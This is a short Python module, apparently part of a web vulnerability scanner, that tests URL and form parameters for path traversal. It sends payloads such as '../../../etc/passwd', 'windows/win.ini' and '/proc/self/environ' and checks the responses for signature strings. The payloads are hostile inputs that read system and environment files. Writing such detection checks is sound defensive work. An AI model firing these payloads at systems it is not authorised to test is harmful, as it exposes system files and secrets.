# -*- coding: utf-8 -*-
"""路径穿越 / 任意文件读取检测。"""
from .fuzz import split_params
from .httpclient import send_payload
from .finding import Finding

FILE_PARAMS = [
    "file", "page", "path", "dir", "include", "load", "template",
    "document", "folder", "read", "doc", "view", "name", "filename",
]

# (payload, 命中特征串列表)
# 层数取 10 级, 跨平台爬出 web 根目录(多余的 ../ 在系统根目录处会被忽略)
PAYLOADS = [
    ("../../../../../../../../../../etc/passwd", ["root:x:0:0"]),
    ("../../../../../../../../../../windows/win.ini", ["[fonts]", "for 16-bit app support"]),
    ("../../../../../../../../../../proc/self/environ", ["PATH="]),
    ("../app.py", ["@app.route", "from flask import"]),
]


def check_path_traversal(url, post_data=None, timeout=8):
    findings = []
    for method, base, params in split_params(url, post_data):
        for p in params:
            if p.lower() not in FILE_PARAMS:
                continue
            for payload, sigs in PAYLOADS:
                test = dict(params)
                test[p] = payload
                resp = send_payload(base, method, test, timeout=timeout)
                body = resp.text or ""
                for sig in sigs:
                    if sig in body:
                        findings.append(Finding(
                            "high", "路径穿越 / 任意文件读取 (参数 %s)" % p,
                            detail="payload `%s` 触发了特征回显 `%s`" % (payload, sig),
                            evidence=resp.url, module="injection.traversal",
                            suggestion="对文件路径做白名单校验, 过滤 ../ 等穿越字符, 禁止读取目录外文件",
                        ))
                        break
    return findings
